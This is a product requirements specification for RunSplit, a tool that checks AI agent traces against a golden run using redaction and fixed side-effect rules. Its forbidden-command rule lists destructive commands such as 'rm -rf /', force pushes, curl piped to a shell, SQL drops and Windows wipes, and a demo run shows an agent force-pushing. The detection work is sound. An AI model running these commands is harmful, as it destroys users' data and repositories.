# RunSplit V1: testable requirements

Written by product, Sat 5 Dec 2026, Sydney, for #4344. Sources: PRODUCT.md (this folder); legal's guardrails T1 to T31 (hq legal/2026-12-05-tracegate-v1-guardrails-4346.md; text marked "exact" is word for word); the strategist's brief (hq strategy/2026-12-05-tracegate-v1-positioning-4345.md); the accountant's wording (#4347); it-ops' setup (#4348); Aria's rulings on #4344 (comments 28029 and 28123). Where the strategist and legal differ, legal wins. Each P line is a promise with a "Proven when" check a stranger can run. Revised the same day after an independent review (6.5/10, 15 findings, all applied). Visual design (type, colour, spacing) is owned by `DESIGN.md` at the repository root, written by product and marketing-ck and committed on develop before the engine splits the work (Aria, comment 28123); the Variant D rules that can be tested are written into P7 here. Legal's T4, T10 and T13 say "SQLite"; for this PostgreSQL build, "search the file" means a text search of every column of every table.

## 0. Fixed facts
- Bun 1.4.2, the engine host pin (Engine 15.2.2). Known Bun 1.4.2 issue: an idle timeout can close a connection a transaction is holding (#3167); keep every database transaction short and inside one request.
- PostgreSQL through Bun.sql. The app reads `DATABASE_URL` and `PORT` (default 5250). Tests read only `TRACEGATE_TEST_DATABASE_URL`, and test setup stops with a plain message if that database's name does not end in `_test`, so tests can never touch the app's data.
- Schema changes are numbered migration files run at start; a fresh empty database reaches the current schema with one start.
- Nothing in V1 sends email, takes payment, makes accounts, fetches any address, calls an AI model, or runs any command found in a trace.
- Everything taken from a trace is HTML-escaped wherever it is shown.
- Times are stored in UTC and shown as Sydney time, `YYYY-MM-DD HH:mm`.
- Configuration, never hard-coded: `CONTACT_EMAIL=hello@codingkoala.io`; `HOSTING_COUNTRIES` starts empty; `LEGAL_LAST_UPDATED` is a calendar date in `YYYY-MM-DD` format and defaults to `2026-12-06`. No visible text ever shows a bracketed placeholder such as "[to be added]" (Aria, 28123); the only bracketed text on any page is `[secret hidden]`, `[email hidden]` and `[phone hidden]`.
- No emoji or dingbat characters in any page, report or script output (Aria, 28123).
- RunSplit is source available under the Functional Source License, Version 1.1, with MIT as the future licence (FSL-1.1-MIT) in `LICENSE`. Always describe RunSplit as source available and never as open source. `check-trace.mjs` is under the MIT licence. fflate's MIT licence text is in `THIRD-PARTY-NOTICES.md`.

## 1. Promises

### P1. Suites
1. A suite has a name (1 to 80 characters), a slug made from it (lower case, `a-z0-9-`, unique; a clash adds `-2`, `-3`), an optional description, rules (P5) and at most one golden run.
2. Create a suite from the front page or `POST /api/suites` (`{"name": "...", "description": "..."}`). The front page form sends the name to `POST /suites`. It redirects to the new suite on success and keeps an invalid name with a field message on the front page (FORM-1). Rename the description from the suite page.
3. Delete Suite asks once on the page ("Delete this suite and its {n} runs? This can't be undone.") and then removes the suite, its runs, steps and rules in one transaction: no soft delete (T10).
4. Pages: `/` (front), `/suites/:slug` (suite), `/suites/:slug/runs/:runId` (run), `/privacy` and `/terms`. The legal pages serve the texts in `integrity/product/legal-pages.md` word for word, with the date from `LEGAL_LAST_UPDATED` and email links from `CONTACT_EMAIL`.

Proven when: tests create two suites with the same name and get two slugs; the front page form redirects to a saved suite and keeps an invalid name beside its message; saving a description shows it on the next suite page load; confirming deletion of a suite holding a run with a unique marker string leaves no marker in any text column. Tests compare both legal pages with the recorded text at the default date and a configured date, and check that email addresses are links and no placeholder appears.

### P2. Adding runs (three ways, same result)
1. **Web:** a form on the suite page takes a file or pasted text, plus an optional label (up to 80 characters, for example a model or prompt version). Above the form, exact (T3): "Upload only traces you're allowed to share. Remove client code, personal details and real keys first if you can. RunSplit keeps what you upload until you delete it."
2. **API:** `POST /api/suites/:slug/runs` with the trace as the body and optional `?label=`. Any content type is accepted. Answers JSON: `run_id`, `verdict` (`PASS`, `FAIL` or `NO_GOLDEN`), `first_difference` (or null), `rules` (name, result, reason), `hidden` (counts by kind), `url`. An unknown slug creates the suite with default rules and says so in a `note` field (never block).
3. **Command line:** `bun run gate <suite-slug> <trace-file> [--label <text>]` stores the run and prints the verdict, the first difference, each failed rule and, when the suite was just created, the line "Created suite {slug} with default rules." Exit codes: 0 PASS or NO_GOLDEN (every rule passing), 1 FAIL, 2 the file could not be read at all.
4. The API help (`GET /api`) and `bun run gate --help` print the T3 sentence.
5. The format is detected from the content, never from the file name (section 2).
6. Size, in this order: a JSONL file over 10 MB is cut to its first 10 MB of whole lines; a single JSON document (OTel, MCP, steps array) up to 50 MB is read whole; then steps beyond 5,000 are dropped. When anything is cut the run says, exact: "This trace was too large to keep whole. We kept the first {n} steps." A single JSON document over 50 MB is the `too-large-json` edge case (section 3).
7. Suite slug lookup normalizes capitalization before auto-creating a suite. A new suite and its first run are saved together. If storage fails, the failed ingest is counted when the database is available.

The gate uses exit 2 for every invocation that refuses to save a run, including an unreadable file. This interpretation of P2.3 is open for confirmation.

The API status codes are assumptions open for confirmation. Suite and run creation use 201. Invalid JSON, invalid names, trace parse errors and overlong labels use 400. A server error uses 500 and a database outage uses 503.

Proven when tests add the same fixture by web form, API and command line and get the same steps, hidden counts and verdict. The over-size fixture is stored cut with the sentence. The web form returns the trace error and keeps the pasted text and label. The API tests cover response fields, the new-suite note and the status codes above. Gate tests cover exit 0, 1 and 2, show the T3 sentence on help, and return the same verdict for differently capitalized slugs. A failed first run leaves a failed-ingest usage row, and retrying successfully reports that the suite was created.

### P3. Hiding secrets and personal details before storage (T4 to T9)
1. Redaction runs on every parsed string value (keys and values, at any depth, including JSON text inside strings) before the first write to the database, a log line, an error report, a temp file or the usage counts. Raw uploaded text is never written anywhere; unreadable lines are dropped without being stored.
2. **By field name:** a value whose key, split on `_`, `-` and case changes, has a whole word equal to TOKEN, SECRET, PASSWORD, PASSWD, KEY, APIKEY, AUTH, AUTHORIZATION, CREDENTIAL or COOKIE becomes `[secret hidden]`, if it is a string of 8 or more characters, not only digits, and not a reference (`${...}`, `$NAME`, `%NAME%`). Numbers are never hidden by name, so `max_tokens: 4096` stays; `author` and `tokens` are not whole-word matches (TOKENS is not TOKEN), so `total_tokens: "12345678"` stays.
3. **By shape, anywhere, as whole tokens:** `sk-`, `sk-proj-` or `sk-ant-` then 20 or more letters, digits, `_` or `-`; `sk_live_`, `rk_live_`, `sk_test_`; `ghp_`, `gho_`, `ghs_`, `github_pat_`; `glpat-`; `npm_` plus 36 letters or digits; `xoxb-`, `xoxp-`; `AKIA` plus 16 capitals or digits; `AIza` plus 35 characters; a JWT (`eyJ` then three dot-separated base64url parts); a `-----BEGIN ... PRIVATE KEY-----` block to its END line; the password part of a URL of the form scheme, user, colon, password, `@`, host; the value after `Bearer ` or `Basic ` in any string. Each becomes `[secret hidden]`.
4. **Personal details:** email addresses become `[email hidden]`. A phone number is 9 to 15 digits that either start with `+`, or start with `0` or `(` and contain at least one space, dash or bracket between digits (a dot is not a separator, so decimals stay); it becomes `[phone hidden]`. A run of digits with no separators and no `+` is never a phone number, so ids, epoch times, versions, dates and hashes stay. A phone number is read as digit groups joined by one space or one dash (brackets may wrap the first group); it ends before a group whose next character is a different separator, so a date or time after it stays, and a new number starts at a group beginning with 0, + or ( once the current one holds 9 digits.
5. Every run screen and DIFF-REPORT.md shows the counts, for example "Hidden before saving: 2 secrets, 1 email, 0 phone numbers.", never any part of a hidden value (T6). Next to the counts, exact (T8): "RunSplit hides keys, passwords, emails and phone numbers it recognises. It can miss some. Check a trace before you upload it."
6. A found value is never sent anywhere (T7). Golden and candidate are both redacted the same way, so a changed key never shows as a difference (T9).

Proven when: the `marker-*` fixtures (one per format, each with a unique fake key, email and phone number) are added; then a full text search of every table, the server log output and the system temp folder finds none of the three values; the run screen shows `[secret hidden]`, `[email hidden]` and `[phone hidden]` where they were; the `secret-false` fixture hides nothing. Tests check that the run screen and DIFF-REPORT.md end the counts with a full stop before the T8 sentence.

### P4. Comparing with the golden run
1. **Steps.** Each format becomes a list of steps: `index` (from 1), `tool`, `args` (an object), `status` (`ok` or `error`), and when recorded: `exit_code`, `output` (first 2,000 characters, redacted), `tokens`, `duration_ms`, `cwd`.
2. **Step kinds,** worked out from the tool and arguments:
   - `edit`: tools `Edit`, `MultiEdit`, `Write`, `NotebookEdit`, `str_replace_editor`, `str_replace_based_edit_tool`, `apply_patch`, `write_file`, `edit_file`, `create_file`, or any tool whose arguments hold a path (`file_path`, `path`, `filename`, `target_file`) and content (`content`, `new_string`, `patch`, `diff`).
   - `shell`: tools `Bash`, `shell`, `run_terminal_cmd`, `exec_command`, `run_command`, `terminal`, or arguments with a `command` or `cmd` string.
   - `test`: a `shell` step that runs a test command, worked out like this:
     1. Lower-case the command, collapse whitespace and split it into segments exactly as in P5.3.
     2. Skip leading segments whose segment start begins with `cd`. The first remaining segment is the candidate.
     3. In the candidate, find the segment start as in P5.3.
     4. The step is a test only if the candidate's segment start, joined with spaces, starts with one of these, and the listed text ends at a space or the end of the segment: `bun test`, `bunx vitest`, `bunx jest`, `npm test`, `npm t`, `npm run test`, `pnpm test`, `pnpm run test`, `yarn test`, `yarn run test`, `npx vitest`, `npx jest`, `vitest`, `jest`, `pytest`, `python -m pytest`, `python3 -m pytest`, `uv run pytest`, `poetry run pytest`, `go test`, `cargo test`, `dotnet test`, `mvn test`, `gradle test`, `./gradlew test`, `phpunit`, `rspec`.
     5. Every separator anywhere in the command must be `&&`. So `cd app && npm test` is a test. `cd app || npm test` and `; npm test` are shell steps.

     A test word anywhere else (a commit message, a file name, a comment) does not make a test. A `command -v` or `command -V` lookup or a sudo list-mode permission check is a shell step when it is the candidate.
   - `read` (`Read`, `Grep`, `Glob`, `read_file`, `list_dir`, `search`) and `other`.
3. **Normalising before comparing:** keys sorted; backslashes in paths become `/`; a path under the run's `cwd` is made relative to it; fields named `id`, `tool_use_id`, `call_id`, `span_id`, `trace_id`, `timestamp`, `time`, `start_time`, `end_time`, `duration_ms`, `tokens` and `output` are ignored. What is compared on an aligned pair: for `edit` steps, the tool and the path only (the edited text always differs between real runs); for `shell` and `test` steps, the command; for `read` and `other` steps, every remaining argument. Edit content fields (`content`, `new_string`, `old_string`, `patch`, `diff`) are never compared.
   Shell commands are also trimmed, with runs of whitespace made one space.
4. **Alignment.** The two step lists are lined up by a longest-common-subsequence match on the tool name alone, computed with the standard dynamic-programming table and read back from the end; on a tie, the candidate step is dropped first. Aligned pairs share a tool; unaligned steps fall in gaps between aligned pairs.
5. **Differences.** Walking the alignment from the start, each place that is not an exact match is a difference. In a gap, golden and candidate unaligned steps are paired in order as `tool-changed`; leftovers are `test-missing` or `step-missing` (golden) and `step-added` (candidate). On an aligned pair, `path-changed` if the normalised path differs, otherwise `args-changed` if any other normalised argument differs. The **first difference** is the first one met. Kinds and plain reasons:
   - `tool-changed`: "Step {n}: the agent used {candidate tool} where the golden run used {golden tool}."
   - `path-changed`: "Step {n}: the agent worked on {candidate path} instead of {golden path}."
   - `args-changed`: "Step {n}: same tool, different arguments: {field list}."
   - `test-missing` (a golden `test` step): "Step {n}: the golden run ran the tests here; this run didn't."
   - `step-missing`: "Step {n}: the golden run did {tool} here; this run didn't."
   - `step-added`: "Step {n}: this run did {tool}, which the golden run didn't."
   Step numbers are the candidate's when it has the step, otherwise the golden run's, and the reason says which.
6. **Run screen (operator surface):** when there is a difference, the first visible item is a callout naming the first difference, its kind and reason, linked to that step. The next actions come before the verdict, findings summary, hidden counts and notices. The two runs follow side by side in alignment order with gaps for missing steps, followed by the run actions and closing prose. Every differing step carries its own inline callout (kind and reason) on the step itself, and each differing argument is marked in place with a text label as well as colour. Each failed rule shows as an inline callout on the step it cites; rules that cite no single step (`budget`, and `tests-after-edit` with no later test) appear in one summary line under the verdict. There is no separate table of findings (28123). Two rules may cite the same step.
7. A suite with no golden run: rules still run; the verdict is FAIL if a rule fails (exit 1), otherwise `NO_GOLDEN` (exit 0); the screen says "No golden run yet. Promote your reference run to compare future runs with it." The first run added to a suite is never made golden by itself.
8. **Promote to golden** sets this run as the suite's golden run (the old golden run stays as an ordinary run) and recomputes nothing already stored; the next run compares with the new golden. **Delete run** removes the run and its steps at once (T10); deleting the golden run leaves the suite with none.

A saved run keeps the golden run it was compared with. If that golden run is deleted, the candidate's stored first difference stays visible. This interpretation of P4.8 is open for confirmation.

Proven when each `pair-*` fixture in section 5 gives exactly the first difference listed there and the rule fixtures give the listed step kinds. `command -v pytest` and sudo permission checks with `-l`, `--list`, `-nl` or `-ll` are shell steps. `command -p pytest` is a test step. Omitting a golden `npm test || true` step gives `step-missing`, and omitting a golden `npm test` step gives `test-missing`. Tests confirm the next run uses the new golden after promotion and the candidate's stored first difference stays visible after deletion of its reference. The run page test checks that the callout comes before the next actions and verdict when there is a difference.

### P5. Side-effect rules (per suite, fixed logic, no model)
Set on the suite page in one form; stored as JSON; each rule can be switched off. Defaults for a new suite are in brackets.
1. `tests-after-edit` [on]: after the last `edit` step there is a `test` step with status `ok` (exit code 0 if recorded). No `edit` step: passes with "No file edits in this run." Reason when it fails: "The agent edited {path} at step {n} and didn't run the tests afterwards."
2. `write-paths` [off; a list of path prefixes]: The run root is the `cwd` of the first step that records one. Every `edit` step's path is normalised first:
   1. Backslashes become `/`.
   2. A relative path is resolved against the step's own `cwd` when recorded, otherwise against the run root.
   3. `.` and `..` parts are resolved.
   4. The result is made relative to the run root.

   A path that ends up outside the run root, or starts with `..`, always fails. With no `cwd` recorded anywhere, paths are resolved as written, and one that climbs above its start with `..` fails.

   The relative path then matches a prefix only at a `/` boundary. Prefixes are normalised the same way, with any trailing `/` removed. A prefix of `.` or `/` covers every path inside the run root. So the prefix `src` covers `src` and `src/a.ts`, but not `src2/a.ts`. `src/../.github/ci.yml` is `.github/ci.yml`. An edit of `a.ts` in a step whose `cwd` is `<root>/src` is `src/a.ts`.

   Reason: "Step {n} wrote to {path}, outside {prefixes}."
3. `forbidden-commands` [on]: checked in the command of every `shell` step, including `test` steps, and every string argument of a tool whose name contains `sql` or `query`. Each shell command is lower-cased, whitespace collapsed, and split into segments at `;`, `&&`, `||`, `|&`, `|`, `&` and new lines.

   **Quotes.** A `'` or `"` opens a quoted span only when the same character appears later. The span ends there. Inside a span nothing separates, and the other quote character is literal. An unmatched quote is an ordinary character. There are no backslash escapes. Empty segments are dropped.

   **Segment start.** Repeat steps 1 to 3 until a pass changes nothing, then apply step 4.

   1. The first word is unquoted. If it starts with `/` or a drive letter and colon, keep only the text after its last `/` or backslash, without a trailing `.exe`. `./gradlew` stays as written.
   2. Drop leading words matching `^[a-z_][a-z0-9_]*=`.
   3. For `sudo`, `doas`, `env`, `time`, `nohup`, `nice`, `command` or `exec`, drop the word and the option words after it (words starting `-`). These options also drop the next word unless they contain `=`: `sudo` and `doas` `-u`, `-g`; `env` `-u`, `-c`, `-s` (the lower-cased `-C` and `-S`); `nice` `-n`; `exec` `-a`. Keep `command` at the segment start when its options look up an executable with `-v` or `-V`. Keep `sudo` at the segment start in list mode (`--list` or `-l` alone or in a short-option group).
   4. Once stable, if the first word is `git`, drop the words before the subcommand: `-c` (that is `-C` or `-c`), `--git-dir`, `--work-tree` and `--namespace`, each with the next word unless written with `=`, plus any other word starting `-`.
   5. If the first word is `sh`, `bash`, `zsh`, `pwsh` or `powershell` and a later word is `-c` or `-command`, unquote the next word and check it as a shell command with the same rules. Findings cite the same step.

   SQL text is split into statements at `;` only, even inside quotes. Lower-case each statement, collapse whitespace including new lines, trim and drop empty statements. Check every statement from an SQL tool against the enabled built-ins and patterns. For a database client, check each statement in the unquoted word after every `-c`, `-e`, `--command` or `--execute` for `sql-drop` and `sql-delete-all`, and keep the SQL checks on the whole segment for positional SQL. `DELETE FROM x` followed by `WHERE id=1` on the next line passes. `psql -c "select 1; drop table notes"` fails on `sql-drop`. All other shell text keeps the shell split.

   Built-in list (each can be switched off by name). Each check uses the segment start.
   - `rm-root`: a segment starting `rm` with both a recursive flag (`-r`, `-R`, `--recursive`) and a force flag (`-f`, `--force`), combined or separate, in any order, and a target exactly `/`, `/*`, `~`, `~/`, `*` or `.`. So `rm -fr /` is a hit and `rm -rf /tmp/x` is not.
   - `force-push`: after `git push`, a word that is `--force`, matches `^-[a-z]*f[a-z]*$`, or matches `^\+\S+$`. `--force-with-lease` is never a hit.
   - `hard-reset`: `git reset --hard`; `git-clean`: `git clean` with force and directory flags, separate or combined (`-fd`, `-df`, `-f -d`). Flags are always matched as whole flags, never as substrings.
   - `chmod-777`: `chmod -r 777`.
   - `pipe-to-shell`: a segment whose start begins with `curl` or `wget` followed directly by a segment whose start begins with `sh`, `bash` or `zsh` (any URL text between).
   - `sql-drop`: `drop table`, `drop database` or `truncate table`; `sql-delete-all`: `delete from` with no `where` in the same statement. Both apply only to SQL tools and to shell segments that start a database client (`psql`, `mysql`, `sqlite3`, `sqlcmd`, `mongosh`), never to `echo`, `grep` or other text.
   - `windows-wipe`: `del` with `/s` and `/q`; `format` followed by a drive letter and colon.
   A lead may add plain-text patterns (no regular expressions). Lower-case the pattern and collapse whitespace. A pattern hits when the segment text or the segment start joined with spaces equals the pattern or starts with the pattern followed by a space. Reason: "Step {n} ran a command on your forbidden list: {name or pattern}."
4. `budget` [off; any of max steps, max tokens, max duration in seconds]: compared with the run's totals. A total the trace does not record shows "Not recorded in this trace" and does not fail. Reason: "This run used {value} {unit}; your limit is {limit}."
5. `final-exit` [on]: the run's last step, and the last `test` step if there is one, did not end with status `error` or a non-zero exit code. Reason: "The run ended with a failed step: {tool} at step {n}."
6. `fail-on-difference` [on]: when on, any first difference makes the verdict FAIL; when off, differences are shown but only rules decide.
7. **Verdict:** FAIL if any enabled rule fails, or there is a difference and `fail-on-difference` is on; otherwise PASS (or NO_GOLDEN, P4.7). Shown as the words PASS or FAIL with a text label, never a shield, tick badge or "healthy", "good", "clean" (T21).
8. Changing the rules recomputes the verdicts of runs shown from then on; stored runs keep their steps.
9. Every run screen and DIFF-REPORT.md carries, exact (T20): "RunSplit compares recorded agent traces with fixed rules. It doesn't run your agent, can't see what the trace doesn't record, and can miss problems. A PASS covers this suite's golden run and rules only."

Proven when: each `rules-*` fixture gives exactly the rule results listed in section 5, with the rule switched on and off. A relative edit from a subdirectory is checked against its path from the run root. The prefix `src` covers `src` and `src/a.ts`, and the prefix `/` only covers paths inside the root. After an edit, a successful `command -v pytest`, `sudo -l /usr/bin/pytest` or `sudo --list /usr/bin/pytest` still fails `tests-after-edit` when it is the only shell step. Grouped list options `-nl` and `-ll` give the same result. `psql -c "DELETE FROM staging; SELECT id FROM jobs WHERE active"` fails `sql-delete-all`. The app and bundled checker agree on the results for multiline SQL, multiple SQL statements and commands passed to a shell with `-c`. A failed `npm test` followed by a successful `npm test || true` still fails `final-exit` at the failed step. From the suite form, a valid change appears on the next load and an invalid prefix or limit shows a field message while keeping the form entries.

### P6. CI bundle
1. `GET /suites/:slug/runs/:runId/bundle.zip` downloads `runsplit-{slug}-{date}.zip` holding exactly (T14): `golden.trace.jsonl` (the suite's golden run as redacted RunSplit JSONL), `policy.json` (the rules), `DIFF-REPORT.md` (this run against the golden run) and `check-trace.mjs`. With no golden run, the download button is replaced by "Promote a golden run to make a CI bundle."
2. `check-trace.mjs` starts with legal's T15 three header lines, exact, and ends with the standard MIT License text as published at opensource.org/license/mit, with the copyright line "Copyright (c) 2026 Coding Koalas Pty Ltd". It needs Node 18+ or Bun and no packages. Usage: `node check-trace.mjs golden.trace.jsonl policy.json <candidate-trace>`. It reads the candidate in any section 2 format, redacts it the same way, applies P4 and P5, prints the verdict, the first difference and failed rules, and exits 0 for PASS and 1 for FAIL (2 if a file can't be read).
3. It sends nothing over the network, writes no files and runs nothing from the trace (T16).
4. DIFF-REPORT.md and the script's output both carry, exact (T17): "Exit 0 means this run matched the golden run's steps and passed this suite's side-effect rules. It doesn't mean the agent's work is correct or safe. RunSplit checks recorded traces after a run; it doesn't stop an agent while it runs."
5. DIFF-REPORT.md also holds: suite, golden and candidate labels and dates, the verdict, the first difference with reason, each rule result, the hidden counts and the T8 and T20 sentences.

6. One implementation: the parsing, redaction, comparison and rules code is one source module that the app imports and that is bundled into `check-trace.mjs`, so the two cannot drift.
7. The script reads `golden.trace.jsonl` whole: the 10 MB JSONL cut in P2 applies to uploaded runs, never to the bundled golden file (the golden run already holds at most 5,000 steps). An empty `golden.trace.jsonl` is a golden run with zero steps, compared like any other, never an unreadable file.

Proven when: for every `pair-*` and `rules-*` fixture the script's verdict and first difference equal the app's; the script run with networking blocked and the `rules-destructive` fixture (holding `rm -rf /`) finishes with exit 1 and nothing is run; a bundle made from a golden run whose export is over 10 MB, and one from a golden run with zero steps, each give the same verdict and exit code in the script as in the app for the same candidate; the zip holds exactly the four files; the first three lines match T15 and the file ends with that MIT text.

### P7. Front page, suite page and the demo
1. Front page (the buyer surface, Variant D), in this order: the headline (12 words or fewer), the line under it, a compact before-and-after strip of three cells taken from the demo (golden step 8, regressed step 8, the failed rules), and the main action row. The row holds the create-suite form with its name field, followed by the demo link while the demo suite exists. At most 45 words of prose (headline, sub-line and the strip's captions and labels together) sit above the main action. The demo link, form labels and demo trace content (step numbers, step text and rule names under P10.1) are excluded. Below the main action, a quiet strip holds Free, Pro, the Pro line and the waitlist link. The story line sits lower still.
2. The suite page starts with the next actions. The run page starts with the first-difference callout when there is a difference and then shows the next actions. With no difference, it starts with the next actions. There are three numbered actions, each with a time ballpark: "1. Add a run (about 1 minute)", "2. Promote your reference run (a few seconds)", "3. Download the CI bundle (a few seconds)". An action is marked done when, for that suite, a run exists (1), a golden run is set (2), or a bundle has been downloaded (3). None of these strings appears on these pages: the headline, the sub-line and the story line from PRODUCT.md, "Free:", "Pro Cloud CI Sync" and the waitlist link.
3. After the next actions, the suite page shows "Golden run:" once, then the golden run's label, or its date in Sydney (`YYYY-MM-DD HH:mm`) when it has none. A suite with no golden run shows the P4.7 sentence. The add-run form, the run history (label, date, steps, verdict, first difference kind) newest first as a list, the rules form, the description form and a link to the delete confirmation follow.
4. **Demo suite** "PR Bugfix Agent: Golden vs Regressed Run", made on the first start against an empty database (a settings row records that it was made, so deleting it does not bring it back). It uses an invented repository `notes-api`, invented files and invented people (T2), no "Example" label (#4355). Golden run, 12 steps: read the issue, search, read files, edit `src/notes/search.ts` (step 7), edit `test/notes/search.test.ts` to add a test (step 8), run `bun test` passing (step 9), then show the diff. Regressed run: the same until step 8, where it edits `.github/workflows/ci.yml` instead of the test file, skips the tests and runs `git push --force`. It shows `path-changed` at step 8 and fails `tests-after-edit`, `write-paths` (set to `src/`, `test/`) and `forbidden-commands`.

Proven when: on a fresh test database one start creates the demo, its run page starts with the step 8 callout, shows the three failed rules and holds no `<table>` of findings. Deleting the demo removes its front page link and restarting does not re-create the suite. A page test counts the front page headline (12 words or fewer) and the prose words above the main action (45 or fewer), checks the order in P7.1 and finds one primary button above the Pro strip. Tests find no pitch text on suite and run pages and check the three next actions and their done marks on a suite with no runs, one with a golden run, and one with a downloaded bundle. The next actions come first on a run page without a difference. The suite page tests check the order in P7.3, the single "Golden run:" field on the demo suite, the linked date for an unlabelled golden run, newest-first history and clickable submit buttons.

### P8. Pro Cloud CI Sync waitlist
1. Prices, exact (#4347): "Free: runs on your machine, no account." and "Pro Cloud CI Sync: A$49 a month, including GST. Waitlist only: no payment is taken now."
2. Pro line, exact: "Pro Cloud CI Sync (planned): keeps your team's golden runs and rules in one shared place, so CI in every repository checks against the same baseline, with run history across repositories."
3. The front page shows one waitlist link after the two price lines and the Pro line. With `CONTACT_EMAIL=hello@codingkoala.io`, the link text is "Join the Pro Cloud CI Sync waitlist: email hello@codingkoala.io" and its href is `mailto:hello@codingkoala.io?subject=RunSplit%20Pro%20waitlist`.
4. The link opens the visitor's mail program with the configured `CONTACT_EMAIL` address and the subject "RunSplit Pro waitlist". Changing `CONTACT_EMAIL` changes both the address in the href and the address in the link text.
5. The front page has no waitlist form, email field, news box or waitlist notice. `POST /waitlist` returns 404. RunSplit does not collect or store the visitor's email through the link.
6. The waitlist table has no link to suites, runs or traces (T28). `bun run waitlist:remove <email>` deletes the row.
7. Footer, exact: "RunSplit is a product of Coding Koalas Pty Ltd." On any page that names another company or tool, legal's T23 sentence with exactly the names that page uses (T23 says to list exactly those): "{names} and other names are trademarks of their owners. RunSplit is not affiliated with or endorsed by them." For V1 pages this is "Claude Code and other names are trademarks of their owners. RunSplit is not affiliated with or endorsed by them."

Proven when: a page test finds one mailto link with the exact href and text in P8.3, checks that both reflect the configured address, and finds no email field, news box, notice or waitlist form. A test posts to `/waitlist` and confirms the normal 404 page and that no waitlist row is stored. The `waitlist:remove` command deletes a saved row. The page shows the exact price, Pro and footer lines. The trademark footer's names equal the names from the fixed list (Claude Code, Cursor, Codex, OpenAI, Anthropic, Retrace, Rook) found in that page's product-written text. No product-written text holds a bracket other than the three hidden-value labels.

### P9. Usage counts and storage check
1. Each added run records only what T13 lists: time, input format, number of steps, verdict, names of failed rules (a difference that fails the run is recorded as the rule name `difference`), and whether a bundle was downloaded. A failed ingest records only its time and edge case name. Each row holds the suite's internal number (not its name) so stats can count per suite; deleting a suite leaves its usage rows, which hold no content. The additions to T13's list (`NO_GOLDEN`, the rule name `difference`, failed-ingest rows, the suite number) go to legal before first publish (section 4). No trace text, paths, commands, suite names or secrets. Rows older than 12 months are deleted at each start and every 24 hours.
2. `bun run stats` prints: suites (not counting the demo) and runs per suite, read from the suites and runs tables; FAIL runs by `difference` and by rule; bundle downloads per suite; runs by input format; failed ingests by edge case name (section 3); waitlist joins per 10 suites, from the two table counts with no link between them (T28). With no runs: "No runs yet."
3. **Storage check (gates the words "runs on your machine"):** a test adds the marker fixtures and downloads a bundle, then confirms nothing was sent outside the machine (the test runs with outbound network blocked and every request succeeds) and that only the database, the server log and the system temp folder were written; P3's search finds no marker value in any of them.

Proven when: after a test run, stats prints those numbers; every usage column holds only the listed values; a row dated 366 days ago is deleted and one dated 364 days ago is kept; the storage check passes. The check runs with outbound network blocked and records zero outbound attempts. Every page source holds no http:// or https:// resource other than same-site links and the mailto links.

### P10. Page copy and accessibility
1. Scans in P8 and P10 cover text the product writes. Text that comes from a trace (step arguments, outputs, labels) sits inside elements marked as trace content in the markup and is left out of the scans. No product-written page, report or script text contains a word from the never-use list in PRODUCT.md, including the bare word "all", except inside the sentences this file quotes as exact (T3, T8, T15, T17, T20 and the price lines, which hold "only" and "safe"), which legal requires word for word. "first" is allowed ("the first step that differs") and is scanned only as the market phrases "the first tool", "first to", "world's first", "the first product" and "first of its kind".
2. WCAG 2.2 AA in light and dark themes; full keyboard use with visible focus; PASS, FAIL and every difference carry a text label, never colour alone.
3. No emoji or dingbats (Unicode emoji, U+2700 to U+27BF, U+2600 to U+26FF).

Proven when: a word scan of every page, a DIFF-REPORT.md and the script output finds no banned word; an automated accessibility check (axe) reports no violations on the front, suite and run pages in both themes; a keyboard-only test reaches every control; a character scan finds no emoji.

## 2. Input formats (detected from content, in this order)
| Name | How it is recognised | Steps come from |
|---|---|---|
| `claude-code` | JSONL whose lines have `type` `assistant` or `user` and `message.content` arrays | each `tool_use` block (`name`, `input`); status and output from the matching `tool_result` (`is_error`, `content`) by `tool_use_id`; tokens from `message.usage`; `cwd` from the line's `cwd` |
| RunSplit JSONL (`tracegate-jsonl`) | JSONL whose lines have `tool` and `args` | each line; optional `status`, `exit_code`, `output`, `tokens`, `duration_ms`, `cwd` |
| `otel` | JSON with `resourceSpans` (OTLP) or an array of spans with `name`, `attributes` and `startTimeUnixNano` | spans with a `gen_ai.tool.name` or `tool.name` attribute, in start-time order; arguments from `gen_ai.tool.call.arguments` or `tool.arguments` (JSON text); status from the span status code |
| `mcp` | JSON array of JSON-RPC messages with `method` `tools/call`, or of `{request, response}` pairs | each `tools/call` request (`params.name`, `params.arguments`); status from the response's `isError` or an `error` member |
| `steps-array` | JSON array of objects with `tool` (or `name`) and `args` (or `arguments`/`input`) | each item |

Page copy may say "works with traces from Claude Code and MCP tool runners" only while the `claude-code` and `mcp` fixtures pass (T23). Cursor and Codex are not named in V1: no tested fixture of their native logs exists.

## 3. Edge cases (each an acceptance check; never an error page, stack trace or error code on a web page; pasted text stays in the box)
| Name | When | What the person sees |
|---|---|---|
| `empty` | No file and no text | "Add a trace file or paste its text." beside the form. |
| `unknown-format` | Readable JSON or JSONL matching no row in section 2 | "We couldn't find tool steps in this file. RunSplit reads Claude Code session files, RunSplit JSONL, OpenTelemetry spans, MCP tool calls and JSON step lists." Nothing is stored. Counted as a failed ingest. |
| `not-json` | Neither JSON nor JSONL | As `unknown-format`, starting "This isn't JSON or JSONL (line {n})." |
| `some-bad-lines` | JSONL with some unreadable lines | The readable lines are kept; the run says "We skipped {n} lines we couldn't read: lines {list, first 10}." |
| `no-steps` | A recognised format with zero tool steps | Stored as a run with 0 steps; rules run; the screen says "This trace has no tool steps." |
| `too-large` | A JSONL file over 10 MB, or over 5,000 steps | P2.6; the cut run is kept. |
| `too-large-json` | A single JSON document over 50 MB | "This JSON file is over 50 MB. Save it as JSONL, one step per line, and add it again; JSONL files of any size are accepted." Nothing is stored. |
| `not-text` | A NUL character, or more than 10% control characters other than tab, CR and LF | "This doesn't look like a text file. Add the trace's text." |
| `server-error` | Anything fails while adding a run | "Something went wrong on our side. Your trace wasn't saved; try again." Only the error kind is logged, never trace text. The API answers status 500 with `{"error": "server-error"}`. |
| `db-down` | The database can't be reached | Pages show "RunSplit can't reach its database. Try again in a minute." The service does not exit. |

## 4. Before any public address (not part of the build)
- Legal's T11 rules first: access control per suite, an API key, automatic deletion of runs not opened for 90 days, and the privacy policy saying traces are stored.
- `PRIVACY_POLICY_URL`, `HOSTING_COUNTRIES` (it-ops); HTTPS; trade mark search for "RunSplit" (T24).
- Legal reads the real pages, the bundle and the launch wording; confirms the usage additions (P9.1).
- strategy/prices/tracegate.json and the commercial-rules change for self-serve products (strategist section 4).
- Aria's yes for first publish.

## 5. Fixtures and expected results
